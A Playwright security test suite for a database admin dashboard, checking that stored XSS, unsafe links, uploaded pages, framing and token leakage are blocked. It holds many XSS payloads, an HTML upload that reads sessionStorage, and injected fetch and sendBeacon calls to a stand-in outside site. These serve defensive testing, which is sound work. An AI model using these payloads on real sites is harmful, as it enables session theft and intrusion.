"""Attacks on the dashboard: it shows what strangers wrote to someone who may do everything."""

import base64
import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from urllib.error import HTTPError
from urllib.parse import quote
from urllib.request import Request, urlopen

import pytest
from conftest import refused
from playwright.sync_api import expect

# each would set `pwned`, load something, or change the page if it were read as HTML
MARKUP = [
    "<script>pwned = 1</script>", "<img src=x onerror=pwned=1>", "\"'><svg onload=pwned=1>", "</div></td></table><iframe srcdoc='<script>top.pwned=1</script>'>",
    "<a href=javascript:pwned=1>click</a>", "<style>*{display:none}</style>", "<base href=//evil.example>", "<form action=//evil.example><button>", "<embed src=x>",
]  # fmt: skip
ALL = "".join(MARKUP)
PLANTED = "script:not([src='app.js']), style, base, iframe, object, embed, svg, img[src=x], [onerror], [onload], a[href^='javascript' i], form[action]"
PAGES = [
    "#/collections/public",
    "#/collections/public/edit",
    "#/collections/users/edit",
    "#/logs",
    "#/sql",
    "#/webhooks",
    "#/backups",
    "#/jobs",
    "#/settings",
    "#/system-collections",
    "#/new-collection",
]


def visit(tab, address):
    """Open a page from scratch, and wait until it has what it asked for."""
    waiting = set()
    started, ended = lambda r: waiting.add(r), lambda r: waiting.discard(r)
    tab.on("request", started)
    tab.on("requestfinished", ended)
    tab.on("requestfailed", ended)
    tab.goto("about:blank")
    tab.goto(address)
    expect(tab.locator("main h1, .problem").first).to_be_visible()
    quiet = 0
    while quiet < 3:  # an answer can lead to another request
        tab.wait_for_timeout(15)
        quiet = 0 if waiting else quiet + 1
    for event, handler in (("request", started), ("requestfinished", ended), ("requestfailed", ended)):
        tab.remove_listener(event, handler)


def check_harmless(tab):
    """A script that the browser blocks ends up in the console, where `new_tab` finds it."""
    assert tab.evaluate("typeof pwned") == "undefined", tab.url
    assert tab.locator(PLANTED).count() == 0, tab.url


@pytest.fixture
def ask(server):
    """Sends a request to the `server`, which keeps its settings in memory. Returns the status."""

    def send(method, path, headers=None, body=None):
        data = None if body is None else json.dumps(body).encode()
        request = Request(
            f"http://127.0.0.1:{server[1]}{path}", data, {"Content-Type": "application/json"} | (headers or {}), method=method
        )
        try:
            with urlopen(request, timeout=10) as response:
                return response.status
        except HTTPError as error:
            return error.code

    return send


@pytest.fixture
def notes(app, client, su, targets):
    """`notes`, which everyone may write to, with one record that has markup in every field that takes it."""
    fields = [
        {"type": "text", "name": "title"}, {"type": "editor", "name": "body"}, {"type": "json", "name": "data"}, {"type": "url", "name": "link"},
        {"type": "file", "name": "doc", "maxSelect": 9}, {"type": "relation", "name": "next", "collectionId": app.find_collection("public")["id"], "maxSelect": 1},
    ]  # fmt: skip
    assert (
        client.post("/api/collections", headers=su, json={"name": "notes", "createRule": "", "fields": fields}).status_code == 200
    )
    app.records("public").update(targets["public"].id, {"title": ALL})
    values = {
        "title": ALL,
        "body": ALL,
        "data": json.dumps({ALL: [ALL]}),
        "link": "https://example.com/?%22%3E%3Cscript%3E",
        "next": targets["public"].id,
    }
    files = [
        ("doc", ("<img src=x onerror=pwned=1>.html", STEAL, "text/html")),
        ("doc", ('"><script>.png', b"\x89PNG\r\n\x1a\n" + STEAL, "image/png")),
    ]
    r = client.post("/api/collections/notes/records", data=values, files=files)
    assert r.status_code == 200, r.text
    return r.json()


STEAL = b"<!DOCTYPE html><title>uploaded</title><script>document.title = 'ran ' + Object.values(sessionStorage) + (opener ? Object.values(opener.sessionStorage) : '')</script>"


@pytest.fixture
def elsewhere():
    """Another site. `pages` holds its pages by path, `seen` the paths asked for."""

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):
            site.seen.append(self.path)
            self.send_response(200)
            self.send_header("Content-Type", "text/html")
            self.end_headers()
            self.wfile.write(site.pages.get(self.path, "").encode())

        do_POST = do_GET

        def log_message(self, *args):
            pass

    site = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    site.pages, site.seen, site.url = {}, [], f"http://127.0.0.1:{site.server_port}"
    threading.Thread(target=site.serve_forever, args=(0.02,), daemon=True).start()
    yield site
    site.shutdown()
    site.server_close()


# --- planted markup ------------------------------------------------------------------------------


def test_no_markup_in_records_is_read_as_html(notes, tab):
    visit(tab, "#/collections/notes")
    expect(tab.locator("tbody tr")).to_have_count(1)
    expect(tab.locator("tbody")).to_contain_text(MARKUP[0])
    check_harmless(tab)
    visit(tab, f"#/collections/public?filter={quote(ALL)}")  # in an address, and in the error about it
    expect(tab.locator(".error").first).to_be_visible()
    check_harmless(tab)
    refused(tab)


def test_no_markup_in_the_logs_is_read_as_html(app, tab, ask):
    for text in MARKUP:
        ask("GET", f"/api/{quote(text)}", {"User-Agent": text, "Referer": text, "X-Forwarded-For": text})
    query = "SELECT id FROM _logs WHERE data LIKE '%pwned%'"
    for _ in range(100):  # the server writes them every few seconds
        ids = [r[0] for r in app.logs.db.reader().execute(query)]
        if len(ids) >= 5:
            break
        tab.wait_for_timeout(100)
    assert len(ids) >= 5
    visit(tab, "#/logs")
    expect(tab.locator("tbody")).to_contain_text("GET /api/")
    check_harmless(tab)
    for entry in ids[:5]:
        visit(tab, f"#/logs/{entry}")
        expect(tab.locator("pre")).to_contain_text("userAgent")
        check_harmless(tab)


def test_no_markup_from_settings_and_collections_is_read_as_html(app, client, su, targets, ask, tab):
    """Superusers write these, but a stranger's text can be copied there, and one superuser must not be able to attack another."""
    fields = [
        {"type": "text", "name": "a", "help": ALL[:200], "pattern": "<svg onload=pwned=1>"},
        {"type": "select", "name": "s", "maxSelect": 1, "values": MARKUP},
    ]
    body = {"fields": [*app.find_collection("public")["fields"], *fields], "listRule": f"title != {json.dumps(ALL)}"}
    assert client.patch("/api/collections/public", headers=su, json=body).status_code == 200
    template = {"subject": MARKUP[1], "body": ALL + "{APP_URL} {TOKEN}"}
    assert client.patch("/api/collections/users", headers=su, json={"verificationTemplate": template}).status_code == 200
    hook = {
        "name": MARKUP[1],
        "url": "https://example.com/<img/src=x/onerror=pwned=1>",
        "collections": ["public"],
        "events": ["create"],
    }
    assert ask("PATCH", "/api/settings", su, {"meta": {"appName": ALL[:250], "senderName": ALL[:250]}, "webhooks": [hook]}) == 200
    for page in PAGES:
        visit(tab, page)
        expect(tab.locator(".app-name").first).to_contain_text(MARKUP[0])
        check_harmless(tab)


def test_no_markup_in_sql_answers_and_errors_is_read_as_html(notes, tab):
    visit(tab, "#/sql")
    for query in (
        "SELECT title, body, data FROM notes",
        f"SELECT '{ALL.replace(chr(39), chr(39) * 2)}' AS \"{MARKUP[1]}\"",
        f'SELECT "{MARKUP[1]}" FROM `{MARKUP[1]}`',
    ):
        tab.get_by_label("SQL query").fill(query)
        tab.get_by_role("button", name="Run").click()
        expect(tab.locator("form .error" if "FROM `" in query else "[aria-label=Rows]")).to_contain_text("<img src=x")
        check_harmless(tab)
    refused(tab)


# --- links and files -----------------------------------------------------------------------------


def test_an_unsafe_address_is_only_text(app, notes, tab):
    """The API refuses most of these. They could still come from SQL, a view or an old version."""
    links = [
        "javascript:pwned=1",
        "JaVaScRiPt:pwned=1",
        " javascript:pwned=1",
        "java\tscript:pwned=1",
        "\x01javascript:pwned=1",
        "data:text/html,<script>pwned=1</script>",
        "vbscript:x",
        "//evil.example",
        "https:evil",
    ]
    for i in range(len(links)):
        app.records("notes").create({"id": f"unsafe{i:09}"})
    with app.db.write() as tx:
        tx.executemany("UPDATE notes SET link = ? WHERE id = ?", [(link, f"unsafe{i:09}") for i, link in enumerate(links)])
    visit(tab, "#/collections/notes")
    for i, link in enumerate(links):
        row = tab.locator("tbody tr", has_text=f"unsafe{i:09}")
        expect(row).to_contain_text(link[-8:])
        assert row.locator("a:not([href^='#/'])").count() == 0, link  # only the one of the id
    assert tab.locator("a[href^='https://example.com/']").count() == 1


def test_an_uploaded_page_cannot_reach_the_login(notes, tab):
    visit(tab, "#/collections/notes")
    page, image = notes["doc"]
    for name in (page, image):
        address = tab.locator(f"tbody a[href*='{name}']").first
        assert {"noopener", "noreferrer"} <= set(address.get_attribute("rel").split())
        opened = (
            tab.context.new_page()
        )  # the strongest case: shown as a page instead of downloaded, next to a dashboard that is logged in
        try:
            opened.goto(address.evaluate("a => a.href"))
        except Exception as error:  # noqa: BLE001 - Playwright's own class for "it's a download"
            assert "Download is starting" in str(error)
        assert "ran" not in opened.title()
        opened.close()
    assert all("document is sandboxed" in e for e in tab.errors), (
        tab.errors
    )  # it stops `new_tab` from adding the login there, too
    tab.errors.clear()


# --- other sites ---------------------------------------------------------------------------------


def test_another_site_cannot_frame_the_dashboard(elsewhere, server, tab):
    home = f"http://127.0.0.1:{server[1]}/_/"
    elsewhere.pages["/"] = f"<iframe src='{home}'></iframe><object data='{home}'></object><embed src='{home}'>"
    tab.goto(f"{elsewhere.url}/")
    tab.wait_for_load_state("networkidle")
    assert [f.url for f in tab.frames if f.url.startswith(home) and f.locator("#root").count()] == []
    assert sum("frame-ancestors 'none'" in e for e in tab.errors) == 3, tab.errors
    tab.errors.clear()


HOSTILE = [
    "#/sql?query=DELETE%20FROM%20public", "#/collections/public?delete=1", "#/collections/public/edit?name=x", "#/backups?restore=a.zip", "#/jobs?run=__pbLogsCleanup__", "#/logs?delete=1",
    "#/settings?meta.appName=x", "#/webhooks?url=https://evil.example", "#/collections/..", "#/collections/..%2F..%2F_%2Fsql.js", "#/collections/%2e%2e%2fsettings", "#/collections/%", "#/logs/..",
    "#/logs/..%2Fsettings", "#/collections/public?page=1e999&sort=__proto__", "#/__proto__", "#//evil.example", "#/collections/constructor", "#/new-collection?createRule=",
]  # fmt: skip


def test_a_link_changes_nothing_by_itself(app, targets, tab):
    """Whatever a link to the dashboard says, opening it only reads."""
    app.backups.create("a.zip")
    sent = []
    tab.on("request", lambda r: sent.append((r.method, r.url)))
    for address in HOSTILE:
        visit(tab, address)
        assert tab.locator("dialog").count() == 0
        check_harmless(tab)
    assert [r for r in sent if r[0] != "GET" and not r[1].endswith("/auth-refresh")] == []
    origin = tab.evaluate("location.origin")
    assert all(url.startswith((f"{origin}/_/", f"{origin}/api/", "about:")) for _, url in sent)
    assert all("status of 40" in e for e in tab.errors), tab.errors  # the ones that lead to nothing
    tab.errors.clear()


def test_an_email_link_waits_for_a_click_and_never_sends_the_login(tab):
    """Anyone can write one, and its token can name any collection."""
    sent = []
    tab.on("request", lambda r: sent.append(r) if r.method != "GET" else None)
    for action in (
        "confirm-verification",
        "confirm-password-reset",
        "confirm-email-change",
        "delete",
        "constructor",
        "../../settings",
    ):
        for collection in ("users", "../settings", "x/records/y"):
            token = f"x.{base64.urlsafe_b64encode(json.dumps({'collectionId': collection}).encode()).decode().rstrip('=')}.x"
            visit(tab, f"#/auth/{action}/{token}")
            assert sent == []
            if not action.startswith("confirm-"):
                assert tab.get_by_role("heading", level=1).inner_text() == "This page doesn't exist"
                continue
            for field in tab.locator("form input").all():
                field.fill("a-long-password")
            tab.locator("form button").click()
            expect(tab.get_by_role("alert")).to_be_visible()
            if collection != "users":  # a slash in a name is refused before anything is sent
                assert sent == []
                assert tab.get_by_role("alert").inner_text() == "The requested resource wasn't found."
                continue
            request = sent.pop()
            assert sent == [] and "authorization" not in request.headers
            assert request.url.endswith(f"/api/collections/users/{action}")
    assert all("status of 40" in e for e in tab.errors), tab.errors
    tab.errors.clear()


# --- the login -----------------------------------------------------------------------------------


def test_the_login_token_never_leaves_the_header(app, notes, su, new_tab, ask):
    token = su["Authorization"]
    tab = new_tab(token)
    app.backups.create("a.zip")
    sent = []
    tab.on("request", lambda r: sent.append(r))
    for page in [*PAGES, "#/collections/notes", "#/collections/_superusers"]:
        visit(tab, page)
        assert token not in tab.content() and token not in tab.url
    tab.goto("#/sql")
    tab.get_by_label("SQL query").fill("SELECT 1")
    tab.get_by_role("button", name="Run").click()
    expect(tab.locator("[aria-label=Rows]")).to_be_visible()
    assert len(sent) > 50
    assert [r.url for r in sent if token in r.url or r.headers.get("referer") or token in (r.post_data or "")] == []
    assert any(r.headers.get("authorization") == token for r in sent)
    for _ in range(20):
        rows = [r[0] for r in app.logs.db.reader().execute("SELECT message || data FROM _logs")]
        if any("/api/sql" in r for r in rows):
            break
        tab.wait_for_timeout(300)
    assert any("/api/sql" in r for r in rows) and not [r for r in rows if token in r]


def test_nothing_is_left_after_a_logout(notes, tab):
    visit(tab, "#/collections/notes")
    tab.goto("#/collections/public")
    tab.get_by_role("button", name="Log out").click()
    expect(tab.get_by_role("heading", level=1)).to_have_text("Log in to PyBase")
    assert tab.evaluate("sessionStorage.length + localStorage.length + document.cookie.length") == 0
    assert "example.com" not in tab.locator("body").inner_text()
    tab.go_back()
    expect(tab.get_by_role("heading", level=1)).to_have_text("Log in to PyBase")
    assert tab.locator("table").count() == 0


# --- the policy ----------------------------------------------------------------------------------


def test_the_policy_stops_a_planted_script(elsewhere, tab):
    """If a page had a hole after all, nothing planted there would run, load or get out."""
    elsewhere.pages["/x.js"] = "pwned = 1"
    visit(tab, "#/jobs")
    tab.evaluate("""other => {
        const add = (tag, values) => document.body.append(Object.assign(document.createElement(tag), values));
        add("script", { textContent: "pwned = 1" });
        for (const src of [other + "/x.js", "data:text/javascript,pwned=1", URL.createObjectURL(new Blob(["pwned = 1"]))]) add("script", { src });
        add("div", { innerHTML: "<img src=x onerror='pwned=1'><style>h1{display:none}</style><a href='javascript:pwned=1' id=planted>x</a>" });
        document.getElementById("planted").click();
        add("iframe", { srcdoc: "<script>top.pwned = 1</script>" });
        add("img", { src: other + "/?image" });
        fetch(other + "/?fetch").catch(() => {});
        navigator.sendBeacon(other + "/?beacon");
    }""", elsewhere.url)  # fmt: skip
    tab.wait_for_timeout(300)
    assert tab.evaluate("typeof pwned") == "undefined"
    assert tab.locator("main h1").is_visible()
    assert elsewhere.seen == []
    tab.errors.clear()


def test_the_policy_stops_an_uploaded_script(client, notes, tab):
    """It comes from the dashboard's own address, so `script-src 'self'` lets it through."""
    r = client.post("/api/collections/notes/records", files={"doc": ("evil.js", b"pwned = 1", "text/javascript")})
    visit(tab, "#/jobs")
    tab.evaluate("""src => new Promise(done => {
        document.body.append(Object.assign(document.createElement("script"), { src, onload: done, onerror: done }));
    })""", f"/api/files/notes/{r.json()['id']}/{r.json()['doc'][0]}")  # fmt: skip
    assert tab.evaluate("typeof pwned") == "undefined"
    tab.errors.clear()


# --- the form of a record ------------------------------------------------------------------------


@pytest.mark.parametrize("dots", ["..", "%2E%2E", ".", "..%2F"])
def test_a_link_cannot_make_the_record_form_delete_a_collection(app, notes, tab, dots):
    """A browser shortens `records/..` in an address, so a request about a "record" could reach the collection."""
    sent = []
    tab.on("request", lambda r: sent.append(f"{r.method} {r.url}") if r.method in ("DELETE", "PATCH") else None)
    visit(tab, f"#/collections/notes/records/{dots}")
    delete = tab.get_by_role("button", name="Delete", exact=True)
    if delete.count():
        delete.click()
        tab.get_by_role("button", name="Delete record").click()
        tab.wait_for_timeout(300)
    tab.errors.clear()  # a 404 is a fine answer
    assert sent == []
    assert app.find_collection("notes")


def test_no_markup_in_the_record_form_is_read_as_html(app, client, su, notes, targets, tab):
    fields = [f | {"help": ALL[:200]} if f["name"] == "title" else f for f in app.find_collection("notes")["fields"]]
    fields.append({"type": "select", "name": "tags", "maxSelect": 2, "values": MARKUP})
    fields.append({"type": "select", "name": "tag", "maxSelect": 1, "values": MARKUP})
    public = [f | {"presentable": True} if f["name"] == "title" else f for f in app.find_collection("public")["fields"]]
    assert client.patch("/api/collections/notes", headers=su, json={"fields": fields}).status_code == 200
    assert client.patch("/api/collections/public", headers=su, json={"fields": public}).status_code == 200
    app.records("notes").update(notes["id"], {"tag": MARKUP[1], "tags": MARKUP[:2]})
    visit(tab, f"#/collections/notes/records/{notes['id']}")
    expect(tab.get_by_label("title", exact=True)).to_have_value(ALL)
    expect(tab.get_by_label("body", exact=True)).to_have_value(ALL)
    check_harmless(tab)
    for name in ("title", "body", "link"):  # what it was, and what will be sent
        tab.get_by_label(name, exact=True).fill(f"{MARKUP[0]}{MARKUP[1]}")
    tab.get_by_label("data", exact=True).fill(json.dumps({"__proto__": {"pwned": 1}, MARKUP[1]: MARKUP[1]}))
    expect(tab.get_by_role("complementary", name="What will be sent")).to_contain_text(MARKUP[1])
    check_harmless(tab)
    tab.get_by_role("button", name="Change", exact=True).click()  # the related records to choose from
    expect(tab.locator(".found")).to_contain_text(MARKUP[0])
    check_harmless(tab)
    tab.get_by_role("button", name="Save").click()  # refused: the address isn't one
    expect(tab.locator("[role=alert], .error").first).to_be_visible()
    check_harmless(tab)
    refused(tab)


def test_what_a_stranger_stored_is_not_sent_again(app, notes, server, tab):
    """Saving one field sends that field alone, whatever names and values the record has."""
    sent = []
    tab.on("request", lambda r: sent.append(r) if r.method == "PATCH" else None)
    visit(tab, f"#/collections/notes/records/{notes['id']}")
    tab.get_by_label("title", exact=True).fill("new")
    tab.locator("li", has_text=notes["doc"][0]).get_by_role("button", name="Remove").click()
    tab.get_by_role("button", name="Save").click()
    expect(tab.get_by_text("Nothing yet.")).to_be_visible()
    assert [json.loads(r.post_data) for r in sent] == [{"title": "new", "doc-": [notes["doc"][0]]}]
    record = app.records("notes").get(notes["id"])
    assert record.get("body") == ALL and record.get("doc") == [notes["doc"][1]]
    check_harmless(tab)
